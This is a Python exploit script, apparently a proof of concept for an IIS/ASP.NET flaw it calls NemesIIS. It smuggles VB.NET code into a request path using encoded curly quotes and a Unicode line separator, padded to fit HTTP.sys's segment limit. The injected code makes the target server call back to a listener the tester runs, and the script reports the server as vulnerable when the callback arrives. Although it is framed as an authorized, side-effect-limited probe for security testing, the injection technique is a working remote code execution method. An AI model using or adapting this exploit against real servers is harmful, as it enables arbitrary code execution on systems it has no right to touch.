#!/usr/bin/env python3
"""One-target NemesIIS callback probe for an authorized classic ASP.NET site.

The injected VB.NET makes one HTTP request to a listener controlled by the
tester. It does not run an OS command, read files, or persist on the target.
"""

import argparse
from http.server import BaseHTTPRequestHandler, HTTPServer
import re
import secrets
import socket
import ssl
import sys
import threading
from urllib.parse import quote, unquote, urlsplit


LS = "\u2028"
LQ = "\u201c"
RQ = "\u201d"
MAX_SEGMENT = 255
TARGET_SEGMENT = 247


def parse_origin(value):
    parsed = urlsplit(value)
    if (parsed.scheme not in ("http", "https") or not parsed.hostname
            or parsed.username or parsed.password or parsed.path not in ("", "/")
            or parsed.query or parsed.fragment):
        raise ValueError("target must be an HTTP(S) origin, without a path or credentials")
    _ = parsed.port  # reject malformed explicit ports before opening the listener
    return parsed


def parse_callback(value):
    parsed = urlsplit(value)
    if (parsed.scheme != "http" or not parsed.hostname
            or parsed.username or parsed.password or parsed.path not in ("", "/")
            or parsed.query or parsed.fragment):
        raise ValueError("callback must be an HTTP origin, without a path or credentials")
    if not re.fullmatch(r"[A-Za-z0-9.-]+", parsed.hostname):
        raise ValueError("callback hostname must be an IPv4 address or DNS name")
    return parsed


def build_path(page, callback_host, callback_port, nonce):
    if not re.fullmatch(r"/[A-Za-z0-9_./-]+\.aspx", page, re.IGNORECASE):
        raise ValueError("page must be an existing .aspx path, such as /v.aspx")
    if ".." in page.split("/"):
        raise ValueError("page may not contain parent-directory segments")
    if not re.fullmatch(r"[a-f0-9]{24}", nonce):
        raise ValueError("invalid probe nonce")

    # ASP.NET's generated VB source embeds the physical filename in an
    # #ExternalSource directive. The encoded curly quote and U+2028 line
    # separator allow this short, side-effect-limited VB statement to run.
    lines = (
        RQ + ",1)",
        "With New Net.WebClient",
        ".DownloadString(New UriBuilder(" + LQ + "http" + RQ + "," + LQ
        + callback_host + RQ + "," + str(callback_port) + "," + LQ
        + "n" + nonce + RQ + ").Uri)",
        "End With",
        "'",
    )
    injection = LS.join(lines)
    padding = TARGET_SEGMENT - len(injection)
    if padding < 0:
        raise ValueError("callback name is too long for the HTTP.sys segment limit")
    segment = "A" * padding + injection
    if len(segment) > MAX_SEGMENT:
        raise AssertionError("probe exceeded the HTTP.sys segment limit")
    encoded = quote(segment, safe="(),.:'")
    return "/" + encoded + "/..%20" + page


def send_probe(target, path, timeout, insecure):
    port = target.port or (443 if target.scheme == "https" else 80)
    host_header = target.netloc
    request = (f"GET {path} HTTP/1.1\r\nHost: {host_header}\r\n"
               "User-Agent: NemesIIS-Callback-Probe/1.0\r\n"
               "Connection: close\r\n\r\n").encode("ascii")
    with socket.create_connection((target.hostname, port), timeout=timeout) as raw:
        if target.scheme == "https":
            context = ssl._create_unverified_context() if insecure else ssl.create_default_context()
            connection = context.wrap_socket(raw, server_hostname=target.hostname)
        else:
            connection = raw
        with connection:
            connection.settimeout(timeout)
            connection.sendall(request)
            status = connection.recv(4096).split(b"\r\n", 1)[0]
    return status.decode("latin-1", errors="replace")


def make_handler(expected_path, event, observations):
    class CallbackHandler(BaseHTTPRequestHandler):
        def do_GET(self):
            if self.path != expected_path:
                self.send_error(404)
                return
            observations.append(self.client_address[0])
            event.set()
            body = b"you are vulnerable\n"
            self.send_response(200)
            self.send_header("Content-Type", "text/plain; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, format, *args):
            pass

    return CallbackHandler


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--target", required=True, help="one authorized IIS origin")
    parser.add_argument("--page", required=True, help="existing VB-compiled ASPX path, for example /v.aspx")
    parser.add_argument("--callback", required=True, help="HTTP origin reachable from the target")
    parser.add_argument("--listen", default="0.0.0.0", help="local listener bind address")
    parser.add_argument("--timeout", type=float, default=15, help="seconds to wait for callback")
    parser.add_argument("--insecure", action="store_true", help="skip TLS certificate checks on target")
    parser.add_argument("--dry-run", action="store_true", help="print the request path only")
    args = parser.parse_args()
    if args.timeout <= 0:
        parser.error("timeout must be positive")
    try:
        target = parse_origin(args.target)
        callback = parse_callback(args.callback)
        port = callback.port or 80
        nonce = secrets.token_hex(12)
        path = build_path(args.page, callback.hostname, port, nonce)
    except ValueError as exc:
        parser.error(str(exc))

    print(f"Target: {args.target}")
    print(f"Callback: {callback.scheme}://{callback.netloc}/n{nonce}")
    print(f"Decoded injection segment: {len(unquote(path.split('/')[1]))} characters")
    if args.dry_run:
        print("GET " + path + " HTTP/1.1")
        return 0

    event = threading.Event()
    observations = []
    handler = make_handler("/n" + nonce, event, observations)
    try:
        server = HTTPServer((args.listen, port), handler)
    except OSError as exc:
        parser.error(f"could not bind callback listener: {exc}")
    server.timeout = 0.2
    thread = threading.Thread(target=lambda: serve_until(server, event), daemon=True)
    thread.start()
    try:
        status = send_probe(target, path, args.timeout, args.insecure)
        print(f"Target response: {status}")
        if event.wait(args.timeout):
            print(f"VULNERABLE: matching callback from {observations[0]}")
            return 0
        else:
            print("INCONCLUSIVE: no matching callback before timeout")
            return 2
    except (OSError, ssl.SSLError) as exc:
        print(f"INCONCLUSIVE: target request failed: {exc}")
        return 2
    finally:
        event.set()
        thread.join(timeout=1)
        server.server_close()


def serve_until(server, event):
    while not event.is_set():
        server.handle_request()


if __name__ == "__main__":
    sys.exit(main())
